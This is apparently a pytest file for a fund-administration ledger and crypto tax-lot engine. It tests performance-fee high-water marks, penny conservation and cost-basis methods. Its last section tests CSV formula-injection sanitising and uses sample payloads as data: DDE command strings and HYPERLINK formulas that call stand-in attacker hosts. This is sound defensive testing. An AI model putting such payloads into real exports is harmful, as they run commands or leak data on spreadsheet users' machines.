"""Deterministic offline tests for APEX Institutional Fund Administration & Tax-Lot Engine."""
from __future__ import annotations

import csv
import io
import json
from datetime import date, datetime, timedelta, timezone
from decimal import Decimal

import pytest

from apex.fund.fund_admin_accounting import (
    CSV_FORMULA_PREFIXES,
    FundAdminLedger,
    InvestorAccount,
    SUPPORTED_TAX_METHODS,
    ShareClassTerms,
    TaxLotEngine,
    export_safe_csv,
    safe_csv_cell,
)


def _assert_json_safe(payload: object) -> None:
    """Assert payload serializes cleanly under strict RFC 8259 JSON (no NaN/Inf/Decimal/date)."""
    dumped = json.dumps(payload, allow_nan=False)
    reloaded = json.loads(dumped)
    assert reloaded == payload


def _assert_exact_conservation(ledger: FundAdminLedger) -> None:
    """Assert exact internal conservation and strict penny conservation on serialized statements."""
    assert ledger.conservation_diff == Decimal("0")
    assert ledger.total_lp_net_capital + ledger.total_accrued_fees == ledger.gross_fund_nav

    stmts = ledger.lp_statements()
    _assert_json_safe(stmts)
    summary = stmts["fund_summary"]
    assert summary["conservation_ok"] is True
    assert Decimal(summary["conservation_diff_usd"]) == Decimal("0")

    sum_lp = sum((Decimal(s["net_capital_usd"]) for s in stmts["statements"]), Decimal("0"))
    fees = Decimal(summary["total_accrued_fees_usd"])
    gross_nav = Decimal(summary["gross_fund_nav_usd"])
    assert abs((sum_lp + fees) - gross_nav) <= Decimal("0.01")


# ===========================================================================
# 1. High-Water-Mark (HWM), Hurdle Rate & Management Fee Tests
# ===========================================================================
class TestHWMAndFeeEngine:
    def test_exact_hwm_protection_drawdown_recovery_and_hurdle(self) -> None:
        """LP pays 0 perf fee while recovering below HWM or below HWM + hurdle,
        and exact perf_fee_pct strictly on new profits above max(HWM, hurdle)."""
        terms = ShareClassTerms(
            mgmt_fee_ann=Decimal("0.00"),
            perf_fee_pct=Decimal("0.20"),
            hurdle_ann=Decimal("0.05"),
            min_subscription_usd=Decimal("10000.00"),
        )
        ledger = FundAdminLedger(terms=terms)

        sub = ledger.subscribe("LP_ALPHA", Decimal("100000.00"), date(2026, 1, 1))
        _assert_json_safe(sub)
        _assert_exact_conservation(ledger)

        # Drawdown -20% -> $80,000 (< HWM $100,000): perf fee must be strictly 0.
        ledger.apply_gross_return(Decimal("-0.20"), date(2026, 4, 1))
        acc1 = ledger.accrue_and_crystallize_fees(date(2026, 4, 1), crystallize=False)
        _assert_json_safe(acc1)
        assert Decimal(acc1["accrued_perf_fees_usd"]) == Decimal("0")
        assert ledger.total_accrued_perf_fees == Decimal("0")
        _assert_exact_conservation(ledger)

        # Partial recovery +15% -> $92,000 (still below HWM $100,000): perf fee strictly 0.
        ledger.apply_gross_return(Decimal("0.15"), date(2026, 7, 1))
        acc2 = ledger.accrue_and_crystallize_fees(date(2026, 7, 1), crystallize=False)
        assert Decimal(acc2["accrued_perf_fees_usd"]) == Decimal("0")
        _assert_exact_conservation(ledger)

        # Recover above HWM ($100k) to $103,000 on day 365 — STILL below HWM+hurdle ($105,000)!
        # 92,000 * (103/92) = 103,000 exact via Decimal fraction.
        r_to_103 = (Decimal("103000") / Decimal("92000")) - Decimal("1")
        ledger.apply_gross_return(r_to_103, date(2027, 1, 1))
        acc3 = ledger.accrue_and_crystallize_fees(date(2027, 1, 1), crystallize=False)
        assert Decimal(acc3["accrued_perf_fees_usd"]) == Decimal("0")
        _assert_exact_conservation(ledger)

        # Rise from $103,000 to $125,000 on day 365:
        # Threshold = max($100, $100 * 1.05) = $105/share -> $105,000.
        # Excess profit = $125,000 - $105,000 = $20,000.
        # Exact 20% perf fee = $4,000.00; Net capital = $121,000.00.
        r_to_125 = (Decimal("125000") / ledger.gross_fund_nav) - Decimal("1")
        ledger.apply_gross_return(r_to_125, date(2027, 1, 1))
        cryst = ledger.accrue_and_crystallize_fees(date(2027, 1, 1), crystallize=True)
        _assert_json_safe(cryst)

        assert Decimal(cryst["crystallized_perf_fees_event_usd"]) == Decimal("4000.00")
        assert Decimal(cryst["total_accrued_fees_usd"]) == Decimal("0.00")
        assert Decimal(cryst["total_lp_net_capital_usd"]) == Decimal("121000.00")
        assert Decimal(cryst["gross_fund_nav_usd"]) == Decimal("121000.00")
        _assert_exact_conservation(ledger)

        # Verify HWM ratcheted up to $121.00/share.
        lp_series = ledger.investors["LP_ALPHA"].active_series[0]
        assert lp_series.hwm_per_share == Decimal("121.00")

        # Year 2: Drawdown -20% ($96,800) and close/crystallize in drawdown -> HWM MUST NOT drop!
        ledger.apply_gross_return(Decimal("-0.20"), date(2028, 1, 1))
        cryst_dd = ledger.accrue_and_crystallize_fees(date(2028, 1, 1), crystallize=True)
        assert Decimal(cryst_dd["crystallized_perf_fees_event_usd"]) == Decimal("0.00")
        assert lp_series.hwm_per_share == Decimal("121.00")  # HWM never resets down
        assert lp_series.period_start_nav_per_share == Decimal("96.80")
        _assert_exact_conservation(ledger)

        # Year 3: Recover +25% back to exactly $121,000 (== HWM $121.00/sh, > hurdle ~$101.65/sh)
        # -> 0 perf fee because recovery back to HWM is protected!
        ledger.apply_gross_return(Decimal("0.25"), date(2028, 12, 31))
        acc_rec = ledger.accrue_and_crystallize_fees(date(2028, 12, 31), crystallize=False)
        assert Decimal(acc_rec["accrued_perf_fees_usd"]) == Decimal("0.00")
        _assert_exact_conservation(ledger)

        # Rise to $131,000 (new profit $10,000 strictly above HWM $121,000):
        # Exact 20% perf fee = $2,000.00.
        r_to_131 = (Decimal("131000") / ledger.gross_fund_nav) - Decimal("1")
        ledger.apply_gross_return(r_to_131, date(2028, 12, 31))
        acc_new = ledger.accrue_and_crystallize_fees(date(2028, 12, 31), crystallize=False)
        assert Decimal(acc_new["accrued_perf_fees_usd"]) == Decimal("2000.00")
        assert Decimal(acc_new["total_lp_net_capital_usd"]) == Decimal("129000.00")
        _assert_exact_conservation(ledger)

    def test_uncrystallized_perf_fee_pullback_and_same_day_idempotency(self) -> None:
        """Uncrystallized perf fee re-marks down on pullback; repeated same-day accrual is idempotent."""
        terms = ShareClassTerms(
            mgmt_fee_ann=Decimal("0.02"),
            perf_fee_pct=Decimal("0.20"),
            hurdle_ann=Decimal("0.00"),
            min_subscription_usd=Decimal("10000"),
        )
        ledger = FundAdminLedger(terms=terms)
        ledger.subscribe("LP1", Decimal("100000"), date(2026, 1, 1))

        # +10% on day 30 -> accrues mgmt + perf fee
        ledger.apply_gross_return(Decimal("0.10"), date(2026, 1, 31))
        a1 = ledger.accrue_and_crystallize_fees(date(2026, 1, 31), crystallize=False)
        assert Decimal(a1["accrued_perf_fees_usd"]) > Decimal("0")
        expected_mgmt_30d = (
            Decimal("110000") * Decimal("0.02") * Decimal("30") / Decimal("365")
        ).quantize(Decimal("0.000000000001"))
        assert ledger.total_accrued_mgmt_fees == expected_mgmt_30d

        # Second call on the exact same date must be strictly idempotent (zero extra mgmt fee)
        a2 = ledger.accrue_and_crystallize_fees(date(2026, 1, 31), crystallize=False)
        assert Decimal(a2["mgmt_fee_accrued_delta_usd"]) == Decimal("0")
        assert a2["accrued_mgmt_fees_usd"] == a1["accrued_mgmt_fees_usd"]
        assert a2["accrued_perf_fees_usd"] == a1["accrued_perf_fees_usd"]
        _assert_exact_conservation(ledger)

        # Market drops -15% next day -> below HWM -> uncrystallized perf fee re-marks to 0!
        ledger.apply_gross_return(Decimal("-0.15"), date(2026, 2, 1))
        a3 = ledger.accrue_and_crystallize_fees(date(2026, 2, 1), crystallize=False)
        assert Decimal(a3["accrued_perf_fees_usd"]) == Decimal("0.00")
        assert Decimal(a3["accrued_mgmt_fees_usd"]) > Decimal(a2["accrued_mgmt_fees_usd"])
        _assert_exact_conservation(ledger)

    def test_exact_act365_management_fee_and_perf_fee_order(self) -> None:
        """Management fee accrues at exact mgmt_fee_ann / 365 and reduces pre-perf NAV before perf fee."""
        terms = ShareClassTerms(
            mgmt_fee_ann=Decimal("0.02"),
            perf_fee_pct=Decimal("0.20"),
            hurdle_ann=Decimal("0.00"),
            min_subscription_usd=Decimal("1000"),
        )
        ledger = FundAdminLedger(terms=terms)
        ledger.subscribe("LP1", Decimal("100000.00"), date(2026, 1, 1))
        ledger.apply_gross_return(Decimal("0.20"), date(2027, 1, 1))  # 365 days -> $120,000 gross
        ev = ledger.accrue_and_crystallize_fees(date(2027, 1, 1), crystallize=False)

        # Full 365-day mgmt fee = 120,000 * 0.02 * (365/365) = $2,400.00 exact
        # Pre-perf net capital = 120,000 - 2,400 = $117,600.00
        # Excess above $100,000 HWM = $17,600.00 -> 20% perf fee = $3,520.00 exact
        # LP net capital = 120,000 - 2,400 - 3,520 = $114,080.00 exact
        assert Decimal(ev["accrued_mgmt_fees_usd"]) == Decimal("2400.00")
        assert Decimal(ev["accrued_perf_fees_usd"]) == Decimal("3520.00")
        assert Decimal(ev["total_lp_net_capital_usd"]) == Decimal("114080.00")
        _assert_exact_conservation(ledger)


# ===========================================================================
# 2. Multi-LP Independent Share-Series & Exact Penny Conservation Tests
# ===========================================================================
class TestMultiLPSeriesAccounting:
    def test_multi_lp_entry_during_drawdown_no_free_ride_and_exact_conservation(self) -> None:
        """LP_A suffers -20% drawdown; LP_B enters at the trough; fund rallies +25%.
        LP_A returns to break-even (0 perf fee); LP_B earns +25% and pays exact 20% perf fee!"""
        terms = ShareClassTerms(
            mgmt_fee_ann=Decimal("0.00"),
            perf_fee_pct=Decimal("0.20"),
            hurdle_ann=Decimal("0.00"),
            min_subscription_usd=Decimal("10000"),
        )
        ledger = FundAdminLedger(terms=terms)

        # Day 0: LP_A puts in $100k
        ledger.subscribe("LP_A", Decimal("100000"), date(2026, 1, 1))
        # Day 30: Fund drops -20% -> LP_A at $80k
        ledger.apply_gross_return(Decimal("-0.20"), date(2026, 1, 31))
        ledger.accrue_and_crystallize_fees(date(2026, 1, 31), crystallize=False)
        _assert_exact_conservation(ledger)

        # Day 30: LP_B subscribes $100k at the drawdown trough (gets independent par series!)
        ledger.subscribe("LP_B", Decimal("100000"), date(2026, 1, 31))
        assert ledger.gross_fund_nav == Decimal("180000")
        _assert_exact_conservation(ledger)

        # Day 60: Fund rallies +25% -> Gross NAV = $225,000 ($100k LP_A + $125k LP_B)
        ledger.apply_gross_return(Decimal("0.25"), date(2026, 3, 2))
        ledger.accrue_and_crystallize_fees(date(2026, 3, 2), crystallize=False)
        _assert_exact_conservation(ledger)

        stmts = ledger.lp_statements()
        lp_a = stmts["investors"]["LP_A"]
        lp_b = stmts["investors"]["LP_B"]

        # LP_A recovered strictly to $100,000 == HWM -> $0 perf fee!
        assert Decimal(lp_a["gross_capital_usd"]) == Decimal("100000.00")
        assert Decimal(lp_a["accrued_perf_fee_usd"]) == Decimal("0.00")
        assert Decimal(lp_a["net_capital_usd"]) == Decimal("100000.00")

        # LP_B earned +$25,000 from entry -> exact 20% = $5,000 perf fee, $120,000 net!
        assert Decimal(lp_b["gross_capital_usd"]) == Decimal("125000.00")
        assert Decimal(lp_b["accrued_perf_fee_usd"]) == Decimal("5000.00")
        assert Decimal(lp_b["net_capital_usd"]) == Decimal("120000.00")

        # Exact fund conservation: 100k + 120k + 5k == 225k
        assert Decimal(stmts["fund_summary"]["gross_fund_nav_usd"]) == Decimal("225000.00")
        assert Decimal(stmts["fund_summary"]["total_accrued_fees_usd"]) == Decimal("5000.00")
        assert Decimal(stmts["fund_summary"]["total_lp_net_capital_usd"]) == Decimal("220000.00")

    def test_five_lps_multi_date_subscriptions_partial_full_redemptions_and_365d_conservation(self) -> None:
        """Full institutional lifecycle: 5 LPs entering at staggered NAVs, daily returns &
        daily ACT/365 accruals, multi-series partial redemption, full redemption, crystallization,
        verifying exact penny conservation at EVERY single step (zero float drift)."""
        terms = ShareClassTerms(
            mgmt_fee_ann=Decimal("0.02"),
            perf_fee_pct=Decimal("0.20"),
            hurdle_ann=Decimal("0.04"),
            min_subscription_usd=Decimal("10000"),
        )
        ledger = FundAdminLedger(terms=terms)
        start = date(2026, 1, 1)

        # LP1 subscribes day 0
        ledger.subscribe("LP_1", Decimal("250000.00"), start, name="Sovereign Endowment")
        _assert_exact_conservation(ledger)

        # Simulate 120 daily cycles with staggered subscriptions, returns, and accruals
        daily_pattern = [
            Decimal("0.0045"),
            Decimal("-0.0030"),
            Decimal("0.0060"),
            Decimal("0.0015"),
            Decimal("-0.0055"),
            Decimal("0.0080"),
            Decimal("-0.0010"),
        ]
        for day_idx in range(1, 121):
            d = start + timedelta(days=day_idx)
            r = daily_pattern[day_idx % len(daily_pattern)]
            ledger.apply_gross_return(r, d)
            ledger.accrue_and_crystallize_fees(d, crystallize=(day_idx in (60, 120)))

            if day_idx == 15:
                ledger.subscribe("LP_2", Decimal("150000.00"), d)
            elif day_idx == 30:
                # LP_1 adds a second share series at a different date/NAV!
                ledger.subscribe("LP_1", Decimal("100000.00"), d)
                ledger.subscribe("LP_3", Decimal("75000.00"), d)
            elif day_idx == 45:
                ledger.subscribe("LP_4", Decimal("333333.33"), d)
            elif day_idx == 75:
                ledger.subscribe("LP_5", Decimal("123456.78"), d)

            _assert_exact_conservation(ledger)

        # Partial redemption of LP_1 spanning its first series and part of its second series!
        d_red = start + timedelta(days=125)
        ledger.apply_gross_return(Decimal("0.03"), d_red)
        ledger.accrue_and_crystallize_fees(d_red, crystallize=False)

        # Snapshot series 2 per-share NAV & HWM before partial redemption
        lp1_s2_before = ledger.investors["LP_1"].active_series[1]
        s2_nav_before = lp1_s2_before.net_nav_per_share
        s2_hwm_before = lp1_s2_before.hwm_per_share
        s1_net_before = ledger.investors["LP_1"].active_series[0].net_capital

        partial_amt = (s1_net_before + Decimal("25000.00")).quantize(Decimal("0.01"))
        red_partial = ledger.redeem("LP_1", partial_amt, d_red)
        _assert_json_safe(red_partial)
        assert red_partial["full_redemption"] is False
        assert Decimal(red_partial["net_payout_usd"]) == partial_amt
        assert len(red_partial["series_slices"]) == 2
        assert red_partial["series_slices"][0]["series_closed"] is True
        assert red_partial["series_slices"][1]["series_closed"] is False

        # Per-share NAV & HWM on the remaining unredeemed slice of series 2 must be invariant!
        lp1_s2_after = ledger.investors["LP_1"].active_series[0]
        assert abs(lp1_s2_after.net_nav_per_share - s2_nav_before) < Decimal("1e-10")
        assert lp1_s2_after.hwm_per_share == s2_hwm_before
        _assert_exact_conservation(ledger)

        # Full redemption of LP_4
        d_full = start + timedelta(days=130)
        ledger.apply_gross_return(Decimal("0.02"), d_full)
        red_full = ledger.redeem("LP_4", "FULL", d_full)
        _assert_json_safe(red_full)
        assert red_full["full_redemption"] is True
        assert Decimal(red_full["remaining_lp_net_capital_usd"]) == Decimal("0.00")
        assert ledger.investors["LP_4"].active_series == []
        _assert_exact_conservation(ledger)

    def test_investor_account_dataclass_and_validation_guards(self) -> None:
        """Verify InvestorAccount dataclass defaults and strict fail-closed validation guards."""
        acct = InvestorAccount(lp_id="LP_TEST", name="Test Family Office")
        assert acct.net_capital == Decimal("0")
        assert acct.net_pnl == Decimal("0")
        _assert_json_safe(acct.to_dict())

        terms = ShareClassTerms(
            mgmt_fee_ann=Decimal("0.02"),
            perf_fee_pct=Decimal("0.20"),
            hurdle_ann=Decimal("0.05"),
            min_subscription_usd=Decimal("50000"),
        )
        ledger = FundAdminLedger(terms=terms)

        # Below minimum subscription
        with pytest.raises(ValueError, match="below minimum"):
            ledger.subscribe("LP1", Decimal("10000"), date(2026, 1, 1))

        # Non-finite / bool inputs
        with pytest.raises(ValueError):
            ledger.subscribe("LP1", float("nan"), date(2026, 1, 1))
        with pytest.raises(ValueError):
            ledger.subscribe("LP1", True, date(2026, 1, 1))  # type: ignore[arg-type]

        ledger.subscribe("LP1", Decimal("100000"), date(2026, 1, 10))

        # Backdated event rejected (causal monotonicity)
        with pytest.raises(ValueError, match="non-monotonic"):
            ledger.apply_gross_return(Decimal("0.01"), date(2026, 1, 9))

        # Worse than -100% gross return rejected
        with pytest.raises(ValueError, match="-100%"):
            ledger.apply_gross_return(Decimal("-1.01"), date(2026, 1, 11))

        # Over-redemption rejected without mutating state
        with pytest.raises(ValueError, match="exceeds"):
            ledger.redeem("LP1", Decimal("150000"), date(2026, 1, 11))

        # Unknown investor redemption rejected
        with pytest.raises(ValueError, match="unknown investor"):
            ledger.redeem("NO_SUCH_LP", "FULL", date(2026, 1, 11))

        # Total wipeout (-100%) handled cleanly without ZeroDivisionError
        ledger.apply_gross_return(Decimal("-1.0"), date(2026, 1, 12))
        ledger.accrue_and_crystallize_fees(date(2026, 1, 13), crystallize=True)
        assert ledger.gross_fund_nav == Decimal("0")
        _assert_exact_conservation(ledger)


# ===========================================================================
# 3. Deterministic Crypto Tax-Lot Cost-Basis & Income Ledger Tests
# ===========================================================================
class TestTaxLotEngine:
    def test_fifo_vs_lifo_vs_hifo_vs_avg_cost_exact_numerical_differences(self) -> None:
        """In a rising/volatile market, FIFO, LIFO, HIFO, and AVG_COST produce exact,
        distinct interim realized gains (HIFO strictly minimizes realized gain), and ALL
        FOUR converge to the exact same lifetime realized gain upon full liquidation."""
        results = {}
        full_liq_gains = {}

        for method in SUPPORTED_TAX_METHODS:
            eng = TaxLotEngine(method=method)
            # 3 buys with capitalized entry fees:
            # Lot 1: 1.0 BTC @ $30,000 + $30 fee -> $30,030.00 basis ($30,030/BTC)
            # Lot 2: 1.0 BTC @ $50,000 + $50 fee -> $50,050.00 basis ($50,050/BTC) [HIGHEST]
            # Lot 3: 1.0 BTC @ $40,000 + $40 fee -> $40,040.00 basis ($40,040/BTC) [LATEST]
            b1 = eng.record_buy("BTC", Decimal("1.0"), Decimal("30000"), date(2025, 1, 1), fee_usd=Decimal("30"))
            b2 = eng.record_buy("BTC", Decimal("1.0"), Decimal("50000"), date(2025, 3, 1), fee_usd=Decimal("50"))
            b3 = eng.record_buy("BTC", Decimal("1.0"), Decimal("40000"), date(2025, 6, 1), fee_usd=Decimal("40"))
            _assert_json_safe([b1, b2, b3])

            # Sell 1.5 BTC @ $60,000 with $90 exit fee -> Net proceeds = $89,910.00
            s1 = eng.record_sell("BTC", Decimal("1.5"), Decimal("60000"), date(2025, 9, 1), fee_usd=Decimal("90"))
            _assert_json_safe(s1)
            results[method] = Decimal(s1["realized_total_gain_usd"])

            # Verify mid-stream qty & cost-basis conservation
            mid_summary = eng.tax_summary(mark_prices={"BTC": Decimal("65000")}, as_of=date(2025, 9, 1))
            _assert_json_safe(mid_summary)
            assert mid_summary["conservation"]["qty_conserved"] is True
            assert mid_summary["conservation"]["basis_conserved"] is True

            # Sell remaining 1.5 BTC @ $70,000 with $105 exit fee -> Net proceeds = $104,895.00
            s2 = eng.record_sell("BTC", Decimal("1.5"), Decimal("70000"), date(2025, 11, 1), fee_usd=Decimal("105"))
            _assert_json_safe(s2)
            end_summary = eng.tax_summary()
            _assert_json_safe(end_summary)
            assert end_summary["conservation"]["qty_conserved"] is True
            assert end_summary["conservation"]["basis_conserved"] is True
            assert end_summary["open_lots"] == []
            full_liq_gains[method] = Decimal(end_summary["realized"]["total_realized_gain_usd"])

        # Exact closed-form interim gains:
        # Net proceeds = 1.5 * 60,000 - 90 = 89,910.00
        # FIFO: basis = 30,030 + 0.5*50,050 = 55,055.00 -> gain = 34,855.00
        # LIFO: basis = 40,040 + 0.5*50,050 = 65,065.00 -> gain = 24,845.00
        # HIFO: basis = 50,050 + 0.5*40,040 = 70,070.00 -> gain = 19,840.00
        # AVG_COST: avg = 120,120 / 3 = 40,040 -> basis = 60,060.00 -> gain = 29,850.00
        assert results["FIFO"] == Decimal("34855.00")
        assert results["AVG_COST"] == Decimal("29850.00")
        assert results["LIFO"] == Decimal("24845.00")
        assert results["HIFO"] == Decimal("19840.00")

        # HIFO strictly minimizes realized gain in rising market
        assert results["HIFO"] < results["LIFO"] < results["AVG_COST"] < results["FIFO"]

        # Complete liquidation lifetime gain MUST be identical across all 4 methods:
        # (89,910 + 104,895) - (30,030 + 50,050 + 40,040) = 194,805 - 120,120 = 74,685.00
        for method in SUPPORTED_TAX_METHODS:
            assert full_liq_gains[method] == Decimal("74685.00")

    def test_short_term_vs_long_term_365_day_exact_boundary(self) -> None:
        """Holding <= 365 days is strictly short_term; holding > 365 days (366+ days) is long_term."""
        eng = TaxLotEngine(method="FIFO")
        eng.record_buy("ETH", Decimal("3.0"), Decimal("2000.00"), date(2025, 1, 1))

        # 0 days held (same day) -> short_term
        d0 = eng.record_sell("ETH", Decimal("1.0"), Decimal("2100.00"), date(2025, 1, 1))
        assert d0["matched_slices"][0]["holding_days"] == 0
        assert d0["matched_slices"][0]["term"] == "short_term"
        assert Decimal(d0["realized_short_term_gain_usd"]) == Decimal("100.00")
        assert Decimal(d0["realized_long_term_gain_usd"]) == Decimal("0.00")

        # Exactly 365 days held (2025-01-01 -> 2026-01-01) -> short_term (<= 365d)
        d365 = eng.record_sell("ETH", Decimal("1.0"), Decimal("2500.00"), date(2026, 1, 1))
        assert d365["matched_slices"][0]["holding_days"] == 365
        assert d365["matched_slices"][0]["term"] == "short_term"
        assert Decimal(d365["realized_short_term_gain_usd"]) == Decimal("500.00")
        assert Decimal(d365["realized_long_term_gain_usd"]) == Decimal("0.00")

        # Exactly 366 days held (2025-01-01 -> 2026-01-02) -> long_term (> 365d)
        d366 = eng.record_sell("ETH", Decimal("1.0"), Decimal("3000.00"), date(2026, 1, 2))
        assert d366["matched_slices"][0]["holding_days"] == 366
        assert d366["matched_slices"][0]["term"] == "long_term"
        assert Decimal(d366["realized_short_term_gain_usd"]) == Decimal("0.00")
        assert Decimal(d366["realized_long_term_gain_usd"]) == Decimal("1000.00")

        summary = eng.tax_summary()
        _assert_json_safe(summary)
        assert Decimal(summary["realized"]["short_term_gain_usd"]) == Decimal("600.00")
        assert Decimal(summary["realized"]["long_term_gain_usd"]) == Decimal("1000.00")
        assert Decimal(summary["realized"]["total_realized_gain_usd"]) == Decimal("1600.00")

    def test_avg_cost_moving_average_rebasis_and_income_and_mtm(self) -> None:
        """AVG_COST moving-average basis conservation across interleaved buys/sells,
        plus unrealized MTM (with unpriced assets) and funding/rebate ordinary income ledger."""
        eng = TaxLotEngine(method="AVG_COST")
        eng.record_buy("SOL", Decimal("10"), Decimal("100"), date(2025, 1, 1))   # $1,000
        eng.record_buy("SOL", Decimal("10"), Decimal("200"), date(2025, 2, 1))   # $2,000 (avg $150)
        s1 = eng.record_sell("SOL", Decimal("10"), Decimal("250"), date(2025, 3, 1))
        # Basis = 10 * 150 = $1,500; gain = $2,500 - $1,500 = $1,000
        assert Decimal(s1["realized_total_gain_usd"]) == Decimal("1000.00")

        # Buy another 10 SOL @ $300 -> pool now 10 @ $150 ($1,500) + 10 @ $300 ($3,000) = $4,500 (avg $225)
        eng.record_buy("SOL", Decimal("10"), Decimal("300"), date(2025, 4, 1))
        # Also buy HYPE (left unpriced in MTM check)
        eng.record_buy("HYPE", Decimal("100"), Decimal("20"), date(2025, 4, 1))

        # Funding & rebate ordinary income entries
        f1 = eng.record_funding("BTC", Decimal("125.50"), date(2025, 4, 2), venue="hyperliquid")
        f2 = eng.record_funding("ETH", Decimal("-45.25"), date(2025, 4, 3), venue="hyperliquid")
        r1 = eng.record_rebate("BTC", Decimal("18.75"), date(2025, 4, 4), venue="hyperliquid")
        _assert_json_safe([f1, f2, r1])

        summary = eng.tax_summary(
            mark_prices={"SOL": Decimal("275.00")},
            as_of=date(2026, 3, 15),  # Lot 2 (2025-02-01) is 407d -> LT; Lot 3 (2025-04-01) is 348d -> ST
        )
        _assert_json_safe(summary)

        # Income ledger
        inc = summary["income_ledger"]
        assert Decimal(inc["funding_received_usd"]) == Decimal("125.50")
        assert Decimal(inc["funding_paid_usd"]) == Decimal("45.25")
        assert Decimal(inc["net_funding_usd"]) == Decimal("80.25")
        assert Decimal(inc["rebate_income_usd"]) == Decimal("18.75")
        assert Decimal(inc["total_ordinary_income_usd"]) == Decimal("99.00")

        # Unrealized MTM: 20 SOL @ $275 = $5,500 MV vs $4,500 basis -> +$1,000 unrealized
        unr = summary["unrealized"]
        assert unr["unpriced_assets"] == ["HYPE"]
        assert Decimal(unr["market_value_usd"]) == Decimal("5500.00")
        assert Decimal(unr["cost_basis_usd"]) == Decimal("4500.00")
        assert Decimal(unr["unrealized_gain_usd"]) == Decimal("1000.00")
        # Lot 2 (10 SOL, basis $1,500, MV $2,750) -> +$1,250 LT; Lot 3 (10 SOL, basis $3,000, MV $2,750) -> -$250 ST
        assert Decimal(unr["unrealized_long_term_usd"]) == Decimal("1250.00")
        assert Decimal(unr["unrealized_short_term_usd"]) == Decimal("-250.00")

        # Sell all remaining 20 SOL @ $400 -> proceeds $8,000, basis $4,500 -> gain $3,500
        s2 = eng.record_sell("SOL", Decimal("20"), Decimal("400"), date(2026, 4, 2))
        assert Decimal(s2["realized_total_gain_usd"]) == Decimal("3500.00")
        assert Decimal(s2["realized_long_term_gain_usd"]) == Decimal("3500.00")  # Both lots > 365d on 2026-04-02!
        final = eng.tax_summary()
        assert final["conservation"]["qty_conserved"] is True
        assert final["conservation"]["basis_conserved"] is True

    def test_tax_lot_causal_and_validation_guards(self) -> None:
        """Reject future-dated lot consumption, overselling, negative rebates, and bad methods."""
        with pytest.raises(ValueError, match="unsupported tax-lot method"):
            TaxLotEngine(method="SPEC_ID_BAD")

        eng = TaxLotEngine(method="HIFO")
        eng.record_buy("BTC", Decimal("1.0"), Decimal("50000"), date(2026, 2, 1))

        # Causal violation: cannot sell on Jan 15 when the only lot was acquired Feb 1!
        with pytest.raises(ValueError, match="insufficient causal open quantity"):
            eng.record_sell("BTC", Decimal("0.5"), Decimal("55000"), date(2026, 1, 15))

        # Overselling rejected
        with pytest.raises(ValueError, match="insufficient causal open quantity"):
            eng.record_sell("BTC", Decimal("1.5"), Decimal("55000"), date(2026, 2, 2))

        # Negative rebate rejected
        with pytest.raises(ValueError, match=">= 0"):
            eng.record_rebate("BTC", Decimal("-5"), date(2026, 2, 2))


# ===========================================================================
# 4. Formula-Injection-Safe CSV Export (Audit L-06)
# ===========================================================================
class TestSafeCSVExportAuditL06:
    @pytest.mark.parametrize(
        ("payload", "expected"),
        [
            ("=cmd|'/C calc'!A0", "'=cmd|'/C calc'!A0"),
            ("+SUM(A1)", "'+SUM(A1)"),
            ("-1+1", "'-1+1"),
            ('@HYPERLINK("http://evil.example","leak")', '\'@HYPERLINK("http://evil.example","leak")'),
            ("\t=1+1", "'\t=1+1"),
            ("\r=1+1", "'\r=1+1"),
            ("\n=cmd|'/C calc'!A0", "'\n=cmd|'/C calc'!A0"),
            ("   =SUM(A1:A10)", "'   =SUM(A1:A10)"),
            ("  +1+2", "'  +1+2"),
            ("  -cmd|' /C calc'!A0", "'  -cmd|' /C calc'!A0"),
            (Decimal("-42.50"), "'-42.50"),
        ],
    )
    def test_safe_csv_cell_neutralizes_all_formula_payloads(self, payload: object, expected: str) -> None:
        sanitized = safe_csv_cell(payload)
        assert sanitized == expected
        assert sanitized.startswith("'")
        # Idempotent: applying twice does not double-prefix
        assert safe_csv_cell(sanitized) == sanitized

    def test_safe_csv_cell_preserves_benign_values_and_rejects_non_finite(self) -> None:
        assert safe_csv_cell("LP_ALPHA") == "LP_ALPHA"
        assert safe_csv_cell("100000.00") == "100000.00"
        assert safe_csv_cell(Decimal("1234.56")) == "1234.56"
        assert safe_csv_cell(None) == ""
        assert safe_csv_cell("") == ""
        assert safe_csv_cell(date(2026, 11, 22)) == "2026-11-22"

        with pytest.raises(ValueError, match="non-finite"):
            safe_csv_cell(float("nan"))
        with pytest.raises(ValueError, match="non-finite"):
            safe_csv_cell(Decimal("Infinity"))

    def test_export_safe_csv_sanitizes_headers_and_rows_end_to_end(self) -> None:
        """Both column headers and data rows are neutralized; parsed CSV contains zero dangerous starts."""
        rows = [
            {
                "lp_id": "=cmd|'/C calc'!A0",
                "+note": "+SUM(A1)",
                "pnl": "-1+1",
                "link": '@HYPERLINK("https://attacker.invalid","x")',
                "tab_payload": "\t=1+1",
                "cr_payload": "\r=1+1",
                "safe_col": "Institutional LP",
            }
        ]
        fieldnames = ["lp_id", "+note", "pnl", "link", "tab_payload", "cr_payload", "safe_col"]
        csv_text = export_safe_csv(rows, fieldnames)
        parsed = list(csv.reader(io.StringIO(csv_text)))
        assert len(parsed) == 2

        header, data = parsed[0], parsed[1]
        assert header[1] == "'+note"
        assert data[0] == "'=cmd|'/C calc'!A0"
        assert data[1] == "'+SUM(A1)"
        assert data[2] == "'-1+1"
        assert data[3] == '\'@HYPERLINK("https://attacker.invalid","x")'
        assert data[4] == "'\t=1+1"
        assert data[5] == "'\r=1+1"
        assert data[6] == "Institutional LP"

        # Guarantee zero cell in entire exported CSV begins with any raw trigger character
        for row in parsed:
            for cell in row:
                if cell:
                    assert cell[0] not in CSV_FORMULA_PREFIXES

    def test_ledger_and_tax_engine_csv_exports_neutralize_injected_metadata(self) -> None:
        """End-to-end Audit L-06 test through FundAdminLedger and TaxLotEngine CSV exporters."""
        ledger = FundAdminLedger(
            ShareClassTerms(min_subscription_usd=Decimal("1000"), mgmt_fee_ann=Decimal("0.02"))
        )
        ledger.subscribe("LP_EVIL", Decimal("10000"), date(2026, 1, 1), name="=cmd|'/C calc'!A0")
        ledger.apply_gross_return(Decimal("-0.10"), date(2026, 1, 2))
        ledger.accrue_and_crystallize_fees(date(2026, 1, 2))

        stmt_csv = ledger.export_statements_csv()
        parsed_stmt = list(csv.reader(io.StringIO(stmt_csv)))
        assert len(parsed_stmt) == 2
        assert parsed_stmt[1][1] == "'=cmd|'/C calc'!A0"
        for row in parsed_stmt:
            for cell in row:
                if cell:
                    assert cell[0] not in CSV_FORMULA_PREFIXES

        tax = TaxLotEngine(method="HIFO")
        tax.record_buy("BTC", Decimal("1"), Decimal("50000"), date(2026, 1, 1), note="+SUM(A1)")
        tax.record_sell("BTC", Decimal("0.5"), Decimal("45000"), date(2026, 1, 2), note="@HYPERLINK(1)")
